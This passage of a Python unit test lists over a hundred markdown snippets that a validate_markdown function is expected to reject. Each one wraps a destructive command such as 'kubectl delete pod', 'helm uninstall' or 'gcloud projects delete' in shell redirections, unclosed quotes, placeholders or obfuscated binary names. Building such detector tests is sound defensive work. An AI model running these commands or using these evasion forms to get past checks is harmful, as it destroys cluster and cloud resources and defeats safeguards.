            "inline_redir_err_space": 'Run `2> /dev/null kubectl delete pod foo`.',
            "inline_redir_append_space": 'Run `>> /tmp/x kubectl delete pod foo`.',
            "inline_redir_fd_append_space": 'Run `2>> /tmp/x kubectl delete pod foo`.',
            "inline_redir_heredoc_space": 'Run `<< EOF kubectl delete pod foo`.',
            "inline_redir_heredoc_strip_space": 'Run `<<- EOF kubectl delete pod foo`.',
            "inline_redir_herestr": 'Run `<<<hi kubectl delete pod foo`.',
            "inline_redir_herestr_space": 'Run `<<< hi kubectl delete pod foo`.',
            "inline_redir_rw_space": 'Run `<> /tmp/x kubectl delete pod foo`.',
            "inline_redir_fd_dup": 'Run `2>&1 kubectl delete pod foo`.',
            "inline_redir_fd_dup_close": 'Run `2>&- kubectl delete pod foo`.',
            "inline_redir_fd_dup_space": 'Run `2>& 1 kubectl delete pod foo`.',
            "inline_redir_dup_out_space": 'Run `>& /tmp/x kubectl delete pod foo`.',
            "inline_redir_dup_in_space": 'Run `0<& 3 kubectl delete pod foo`.',
            "inline_redir_noclobber": 'Run `>|/tmp/x kubectl delete pod foo`.',
            "inline_redir_fd_noclobber": 'Run `2>|/tmp/x kubectl delete pod foo`.',
            "inline_redir_noclobber_space": 'Run `>| /tmp/x kubectl delete pod foo`.',
            "inline_redir_quoted_space_out": 'Run `>"/tmp/a b" kubectl delete pod foo`.',
            "inline_redir_quoted_space_herestr": 'Run `<<<"hello world" kubectl delete pod foo`.',
            "inline_redir_empty_dquote_herestr": 'Run `<<<"" kubectl delete pod foo`.',
            "inline_redir_empty_squote_herestr": "Run `<<<'' kubectl delete pod foo`.",
            "inline_redir_empty_ansic_herestr": "Run `<<<$'' kubectl delete pod foo`.",
            "inline_redir_empty_locale_herestr": 'Run `<<<$"" kubectl delete pod foo`.',
            "inline_redir_ansic_escaped_squote_herestr": "Run `<<<$'a \\' b' kubectl delete pod foo`.",
            "inline_redir_dquote_escaped_herestr": 'Run `<<<"a \\" b" kubectl delete pod foo`.',
            "inline_redir_empty_squote_in": "Run `<'' kubectl delete pod foo`.",
            "inline_redir_empty_dquote_out": 'Run `>"" kubectl delete pod foo`.',
            "inline_redir_empty_squote_fd_append": "Run `2>>'' kubectl delete pod foo`.",
            "inline_redir_chained_empty_quotes": "Run `2>\"\" <'' kubectl delete pod foo`.",
            "inline_redir_spaced_empty_dquote_herestr": 'Run `<<< "" kubectl delete pod foo`.',
            "inline_redir_spaced_empty_squote_herestr": "Run `<<< '' kubectl delete pod foo`.",
            "inline_redir_glued_dual_out": 'Run `>/dev/null> /tmp/x kubectl delete pod foo`.',
            "inline_redir_glued_fd_dup_out": 'Run `2>&1>/dev/null kubectl delete pod foo`.',
            "inline_redir_glued_fd_dup_dup": 'Run `2>&1>&2 kubectl delete pod foo`.',
            "inline_redir_spaced_fd_after_redir": 'Run `2>&1 2>/dev/null kubectl delete pod foo`.',
            "inline_redir_glued_in_out": 'Run `</dev/null> /tmp/x kubectl delete pod foo`.',
            "inline_redir_glued_rel_in_out": 'Run `<./in> /tmp/x kubectl delete pod foo`.',
            "inline_placeholder_semicolon_cmd": 'Run `true <a;kubectl>`.',
            "inline_redir_glued_env_out": 'Run `FOO=1> /dev/null kubectl delete pod foo`.',
            "inline_redir_glued_cmd_out": 'Run `kubectl>/dev/null delete pod foo`.',
            "inline_redir_glued_rw": 'Run `<>out kubectl delete pod foo`.',
            "inline_redir_glued_noclobber": 'Run `>|out kubectl delete pod foo`.',
            "inline_redir_glued_unclosed_quote": 'Run `>/tmp/x kubectl delete "unclosed`.',
            "inline_unterminated_quoted_semi_redir": 'Run `>"a;b" kubectl delete "unclosed`.',
            "inline_unterminated_dquote_redir_out": 'Run `foo "bar; >/tmp/x kubectl delete pod foo`.',
            "inline_unterminated_dquote_redir_in": 'Run `foo "bar; </dev/null kubectl delete pod foo`.',
            "inline_unterminated_dquote_herestr_empty": 'Run `foo "bar; <<<"" kubectl delete pod foo`.',
            "inline_unterminated_dquote_redir_err": 'Run `foo "bar; 2>/dev/null kubectl delete pod foo`.',
            "inline_unterminated_squote_redir_out": "Run `foo 'bar; >/tmp/x kubectl delete pod foo`.",
            "inline_unterminated_dquote_and_redir_out": 'Run `foo "bar&&>/tmp/x kubectl delete pod foo`.',
            "inline_unterminated_ansic_redir_out": "Run `foo $'bar; >/tmp/x kubectl delete pod foo`.",
            "inline_unterminated_locale_redir_out": 'Run `foo $"bar; >/tmp/x kubectl delete pod foo`.',
            "inline_unterminated_dquote_glued_dual_out": 'Run `foo "bar; >/tmp/x> /tmp/y kubectl delete pod foo`.',
            "inline_unterminated_dquote_cmd_redir_out": 'Run `foo "bar; kubectl>/dev/null delete pod foo`.',
            "inline_redir_placeholder_out_space": 'Run `> <file> kubectl delete pod foo`.',
            "inline_redir_placeholder_append_space": 'Run `>> <file> kubectl delete pod foo`.',
            "inline_redir_placeholder_in_space": 'Run `< <file> kubectl delete pod foo`.',
            "inline_redir_placeholder_err_space": 'Run `2> <file> kubectl delete pod foo`.',
            "inline_redir_placeholder_herestr_space": 'Run `<<< <input> kubectl delete pod foo`.',
            "inline_redir_placeholder_out_glued": 'Run `><file> kubectl delete pod foo`.',
            "inline_redir_placeholder_err_glued": 'Run `2><file> kubectl delete pod foo`.',
            "inline_redir_placeholder_path": 'Run `>/tmp/<name> kubectl delete pod foo`.',
            "inline_redir_glued_in_out_words": 'Run `<in>out kubectl delete pod foo`.',
            "inline_redir_glued_placeholder_in_out": 'Run `<in><out> kubectl delete pod foo`.',
            "inline_redir_glued_in_fd_dup": 'Run `<in>&1 kubectl delete pod foo`.',
            "inline_redir_glued_in_noclobber": 'Run `<in>|out kubectl delete pod foo`.',
            "inline_redir_glued_herestr_out_space": 'Run `<<<hi> /tmp/x kubectl delete pod foo`.',
            "inline_redir_glued_heredoc_out_space": 'Run `<<hi> /tmp/x kubectl delete pod foo`.',
            "inline_redir_glued_cmd_in_out_space": 'Run `kubectl<in> /tmp/x delete pod foo`.',
            "inline_redir_glued_fd_in_out_space": 'Run `2<in> /tmp/x kubectl delete pod foo`.',
            "inline_redir_glued_env_in_out_space": 'Run `FOO=1<in> /tmp/x kubectl delete pod foo`.',
            "inline_redir_glued_out_in_out_space": 'Run `>/dev/null<in> /dev/null kubectl delete pod foo`.',
            "inline_redir_eq_herestr_in_out_space": 'Run `<<<a=<b> /tmp/x kubectl delete pod foo`.',
            "inline_redir_eq_out_in_out_space": 'Run `>out=<a> /tmp/x kubectl delete pod foo`.',
            "inline_redir_eq_append_in_out_space": 'Run `>>out=<a> /tmp/x kubectl delete pod foo`.',
            "inline_redir_eq_fd_out_in_out_space": 'Run `2>a=<b> /tmp/x kubectl delete pod foo`.',
            "inline_redir_eq_fd_in_in_out_space": 'Run `2<a=<b> /tmp/x kubectl delete pod foo`.',
            "inline_redir_eq_env_out_in_out_space": 'Run `FOO=1>a=<b> /tmp/x kubectl delete pod foo`.',
            "inline_redir_eq_devnull_in_out_space": 'Run `>/dev/null=<a> /tmp/x kubectl delete pod foo`.',
            "inline_redir_eq_double_assign_in_out_space": 'Run `FOO=bar=<a> /tmp/x kubectl delete pod foo`.',
            "inline_redir_eq_append_assign_in_out_space": 'Run `FOO+=<a> /tmp/x kubectl delete pod foo`.',
            "inline_env_placeholder_kubeconfig": 'Run `KUBECONFIG=<path> kubectl delete pod foo`.',
            "inline_env_placeholder_path_slash": 'Run `KUBECONFIG=<path/to/config> kubectl delete pod foo`.',
            "inline_env_placeholder_colon": 'Run `FOO=<project:id> kubectl delete pod foo`.',
            "inline_env_placeholder_dot": 'Run `FOO=<a.b> kubectl delete pod foo`.',
            "inline_path_placeholder_dot_kubectl": 'Run `/opt/<a.b>/bin/kubectl delete pod foo`.',
            "inline_redir_placeholder_path_slash": 'Run `> <path/to/config> kubectl delete pod foo`.',
            "inline_env_placeholder_owner_repo_helm": 'Run `REPO=<owner/repo> helm uninstall x`.',
            "inline_env_placeholder_kind_ns_name": 'Run `OBJ=<Kind/namespace/name> kubectl delete pod foo`.',
            "inline_env_placeholder_multi": 'Run `NS=<namespace> A=<b> kubectl delete pod foo`.',
            "inline_env_placeholder_suffix": 'Run `FOO=x<a> kubectl delete pod foo`.',
            "inline_env_placeholder_after_semi": 'Run `true; FOO=<v> kubectl delete pod foo`.',
            "inline_env_placeholder_after_bang": 'Run `! FOO=<v> kubectl delete pod foo`.',
            "inline_path_embedded_placeholder_kubectl": 'Run `/opt/<ver>/bin/kubectl delete pod foo`.',
            "inline_path_leading_placeholder_kubectl": 'Run `<path>/bin/kubectl delete pod foo`.',
            "inline_env_placeholder_gcloud": 'Run `PROJECT=<project_id> gcloud projects delete x`.',
            "inline_env_placeholder_helm": 'Run `NS=<namespace> helm uninstall x`.',
            "inline_redir_squote_space_herestr": "Run `<<<'a b' kubectl delete pod foo`.",
            "inline_squote_env_assign": "Run `FOO='a b' kubectl delete pod foo`.",
            "inline_env_append_assign": 'Run `FOO+=1 kubectl delete pod foo`.',
            "inline_env_assign_double_space": 'Run `FOO=1  kubectl delete pod foo`.',
            "inline_redir_escaped_space_out": 'Run `>a\\ b kubectl delete pod foo`.',
            "inline_unterminated_squote_semi": "Run `foo 'bar; kubectl delete pod foo`.",
            "inline_unterminated_ansic_semi": "Run `foo $'bar; kubectl delete pod foo`.",
            "inline_escaped_binary_kubectl": 'Run `\\kubectl delete pod foo`.',
            "inline_midquoted_binary_kubectl": 'Run `k"ube"ctl delete pod foo`.',
            "inline_midlocale_binary_kubectl": 'Run `k$"ube"ctl delete pod foo`.',
            "inline_locale_binary_kubectl": 'Run `$"kubectl" delete pod foo`.',
            "inline_redir_amp_out": 'Run `&>/tmp/x kubectl delete pod foo`.',
            "inline_redir_word_amp_out": 'Run `foo &>x kubectl delete pod foo`.',
            "inline_escaped_gt_amp": 'Run `foo \\>& kubectl delete pod foo`.',
            "inline_escaped_lt_amp": 'Run `foo \\<& kubectl delete pod foo`.',
            "inline_escaped_gt_pipe": 'Run `foo \\>| kubectl delete pod foo`.',
            "inline_redir_escaped_target_amp": 'Run `foo >\\x& kubectl delete pod foo`.',
            "inline_redir_squote_target_amp": "Run `foo >'x'& kubectl delete pod foo`.",
            "inline_redir_dquote_target_amp": 'Run `foo >"x"& kubectl delete pod foo`.',
            "inline_redir_ansic_target_amp": "Run `foo >$'x'& kubectl delete pod foo`.",
            "inline_placeholder_amp": 'Run `true <pod>& kubectl delete pod foo`.',
            "inline_placeholder_pipe": 'Run `true <pod>| kubectl delete pod foo`.',
            "inline_redir_word_amp": 'Run `true >x& kubectl delete pod foo`.',
            "inline_redir_then_placeholder_amp": 'Run `true ><pod>& kubectl delete pod foo`.',
            "inline_redir_double_amp": 'Run `true >&& kubectl delete pod foo`.',
            "inline_redir_semi_amp": 'Run `true >;& kubectl delete pod foo`.',
        }
        for name, snippet in bad_snippets.items():
            with self.subTest(name=name):
                errs = validate_markdown(base + "\n" + snippet + "\n")
                self.assertTrue(errs, f"expected {name} to be rejected, but validate_markdown returned []")


if __name__ == "__main__":
    unittest.main()
